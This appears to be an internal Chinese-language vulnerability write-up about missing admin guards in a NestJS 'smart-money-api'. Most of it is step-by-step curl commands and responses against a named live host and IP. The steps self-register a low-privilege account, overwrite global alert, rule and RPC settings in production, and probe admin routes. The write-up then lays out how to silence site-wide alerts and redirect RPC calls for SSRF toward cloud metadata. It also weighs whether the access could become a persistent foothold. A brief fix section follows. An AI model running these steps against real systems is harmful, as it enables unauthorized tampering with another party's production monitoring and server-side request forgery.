# smart-money-api 低权 JWT 访问控制验证写全局配置（NestJS 路由守卫漏挂）

## 0. 一句话
注册一个最低权限账号（role=user、isAdmin=false、permissions=[]）后，`PATCH /api/v1/settings/rules`、`/settings/telegram`、`/settings/rpc` 全部 200 且真实落库、跨账号可见；同前缀的 `/settings/collector` 却正确返回 403「Admin permission is required」——即同前缀路由**部分漏挂 AdminGuard**，可写全站业务配置。

## 1. 前置
- 目标 443 可达；`curl -k --noproxy '*'` 直连（走平台/企业代理会被改写，本类目标最常见假阴性）；证书 CN 与 IP 不一致必须 `-k`。
- 一个可收信邮箱（一次性邮箱即可），用于 `email-verification-code` 自助注册。
- 串行 ≥1.5s，写面验证完即停，不改生产关键阈值。

## 2. 复现步骤

### Step 0 自证最低权限（取 JWT）
```bash
H='https://<API_HOST>'   # 本次 api-smartmoney.yjtech.xyz / 38.255.16.197
C=(--noproxy '*' -k -sS -A "$UA")
curl "${C[@]}" -X POST "$H/api/v1/auth/email-verification-code" \
  -H 'Content-Type: application/json' -d '{"email":"<MAILBOX>"}'
#   → 201 {"expiresIn":600}
curl "${C[@]}" -X POST "$H/api/v1/auth/register" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<MAILBOX>","password":"<PASS>","verificationCode":"<CODE>"}'
#   → 201 {accessToken:"...", user:{role:"user", isAdmin:false, permissions:[]}}
```
```bash
TOK='<accessToken>'
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/auth/me"
#   → 200 {"data":{"role":"user","isAdmin":false,"permissions":[],
#                  "canManageOperations":false,"id":"<ACCOUNT_ID>"}}
```
判据：`permissions` 必须是空数组，否则不能称「低权」，本条结论不成立。

### Step 1 读基线（写后用于回读比对）
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/settings/rules"
#   → 200 [{"code":"大型智能钱包交换","confidence":86,"isEnabled":true,
#            "minimumAmountUsd":100,"severity":"high","transactionTypes":["swap"]},
#           {"code":"观察活动钱包","confidence":62,"isEnabled":true,"severity":"medium"}]
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/settings/telegram"
#   → 200 {"isTelegramEnabled":true,"telegramMinSeverity":"medium",
#           "qualityFilter":{"dedupeWindowMinutes":10,"maxPerHour":20,
#                            "minConfidence":60,"requireTokenMetadata":true,"isEnabled":false}}
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/dashboard/operations"
#   → 200 collector{activeCheckpointCount:8,failureCount:30,latestCheckpoint,latestScanAt}
```

### Step 2 写面（核心证据）
```bash
# ① 全局 smart-money 规则（body 是数组，不是对象）
curl "${C[@]}" -X PATCH "$H/api/v1/settings/rules" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '[{"code":"大型智能钱包交换","confidence":86,"isEnabled":true,"minimumAmountUsd":101,
        "reason":"监控钱包活动和较大的美元名义金额门槛","severity":"high","transactionTypes":["swap"]}]'
#   → 200 {"success":true,"message":"Smart money rules updated","data":[{"minimumAmountUsd":101,...}]}

# ② Telegram 通知质量过滤（只改一个无副作用字段做取证）
curl "${C[@]}" -X PATCH "$H/api/v1/settings/telegram" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"qualityFilter":{"dedupeWindowMinutes":11}}'
#   → 200，GET 回读 11（验证后回写 10 复原）

# ③ RPC 节点列表（必须是空数组）
curl "${C[@]}" -X PATCH "$H/api/v1/settings/rpc" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '[]'
#   → 200 {"message":"RPC endpoints updated","data":[]}
```
判据：三发全 200 **且**换**另一个**低权账号 / 前台回读能看到改后的值（本例 minimumAmountUsd 100→101，用户 A 读到 101）⇒ 真落库且是全局单例（非按用户隔离），不是回显。取证后立即回写原值复原。

### Step 3 阴性对照（证明是漏挂，不是全局鉴权失效）
```bash
curl "${C[@]}" -H "Authorization: Bearer $TOK" "$H/api/v1/settings/collector"
#   → 403 {"message":"Admin permission is required","error":"Forbidden","statusCode":403}  ← 同前缀正确拦截
curl "${C[@]}" -o /dev/null -w '%{http_code}\n' -X PATCH "$H/api/v1/auth/users/<self>/role"   # → 403
curl "${C[@]}" -o /dev/null -w '%{http_code}\n' "$H/api/v1/admin/users"                        # → 403
curl "${C[@]}" -o /dev/null -w '%{http_code}\n' "$H/api/v1/admin/overview"                     # → 403
curl "${C[@]}" -o /dev/null -w '%{http_code}\n' "$H/api/v1/admin/audit-logs"                   # → 403
curl "${C[@]}" -o /dev/null -w '%{http_code}\n' "$H/api/v1/admin/referrals/withdrawals"        # → 403
#   /admin/* 统一 403 "Operations management permission is required"
```
⇒ `settings/{rules,telegram,rpc}` 是逐路由漏挂 admin guard，不是全局鉴权组件失效。这一组对照是本条定性的关键，缺了就只能报「未授权访问」，报不出「漏挂」。

## 3. 危害链（写面 → 实际后果）
1. **全站信号静默**：把 `/settings/rules` 的 `isEnabled` 置 false，或把 `minimumAmountUsd` 抬到极大值 → 全实例（跨租户）智能钱包信号停止产出/不再触达，安全监控被定向关停。
2. **全站告警静默**：PATCH `/settings/telegram`
   ```json
   {"telegramMinSeverity":"critical",
    "qualityFilter":{"isEnabled":true,"minConfidence":100,"maxPerHour":1}}
   ```
   阈值只剩 critical + 置信度 100 + 每小时 1 条 → 实际等价于全站 Telegram 告警静默。**此为危害推演，勿在生产上真写**；取证只改 `dedupeWindowMinutes` 这类无副作用字段。
3. **换全局 RPC 端点 → 服务端主动出站（SSRF）**：PATCH `/settings/rpc` 为攻击者控制的 URL 后，服务端 node 进程会主动 POST `/` 并跟随 302，可回连到源站 IP，也可指向 `169.254.169.254` 云元数据。完整利用与边界见 kb#28304（同主机 SSRF 条目）。

## 4. 可利用性边界（重要，别把这条当立足点）
- `GET /api/docs-json` 零鉴权可读（200 / 13954B / 73 条路径）。逐条核对：settings 族为 `collector`(有 guard)、`rpc`、`rules`、`rules/preview`、`telegram`、`telegram/binding`、`telegram/test`；**全部路径均为 JSON CRUD/查询，无 upload / import / exec / backup / template 类路由** ⇒ 目标不存在「写脚本 → 驻留入口 → 登记会话 → 建隧道」的落地能力，本漏洞不可固化为会话型立足点。
- SSRF 侧：回显通道经 wallet analysis/job 与 tokens/helius、jupiter 两处外呼写面验证**均不回吐响应正文**，故 `/settings/rpc` 的 SSRF 只能做**状态码 2xx oracle**，取不到元数据正文，无法由此直接拿实例临时凭据。
- 未测（如实）：`POST /api/v1/settings/telegram/test` 是否构成向任意 chat 发消息的出站通道；`POST /api/v1/settings/telegram/binding` 的深链绑定后果（见 kb#28368）。

## 5. 判据 / 常见失败原因
1. **`settings/rpc` 必须发 `[]`**：发 `{}` 会被 DTO 拒为 400「Expected array, received object」——最容易被误读成「无权限」。
2. 若三条 PATCH 中任一 403 且 `collector` 也 403，说明该实例整体已管理员化，本条不成立。
3. 若 PATCH 200 但回读值不变，说明是空实现（no-op）；判定一律以回读为准，不看响应文案。
4. 注册返回的 `permissions` 必须为空数组，否则不能称「低权」。
5. 无 `--noproxy '*'` 时若前面有平台抓包代理，PATCH 可能被代理回 200 假象 —— 写面结论必须直连复核。

## 6. 影响定级
high：零成本自助注册即拿到写权限，影响面是全实例/跨租户，且直接覆盖安全监控与出站信任根。未上调 critical 的原因是没有取到凭据正文、不构成 RCE。

## 7. 修复
- `rules` / `telegram` / `rpc` 三处补齐与 `collector` 相同的 AdminGuard；或把整个 `/settings/*` 纳入 admin 中间件（逐个路由挂等于持续漏）。
- `/queues/*`、`/dashboard/*` 至少要求登录 + 角色校验。

## 8. 关联
- kb#28208：同主机零鉴权面（`/api/v1/health` + `/api/docs-json` 泄露组件拓扑与 73 条接口清单）——先读文档拿全路径，再验证本条写面。
- kb#28304：`/settings/rpc` 的二阶 SSRF 完整利用与「只能状态码 oracle」的边界。
- kb#28368：`/settings/telegram/binding` 无限签发机器人绑定深链 + `/wallet-discovery/automation` 同类漏挂。
- 同根因历史结论：`POST /api/v1/queues/{queue}/failed/retry`、`DELETE /api/v1/queues/{queue}/failed` 也只校验登录。
- 检索词：smart-money-api、NestJS、settings/rules、settings/telegram、settings/rpc、collector、AdminGuard、broken access control、missing guard、告警静默。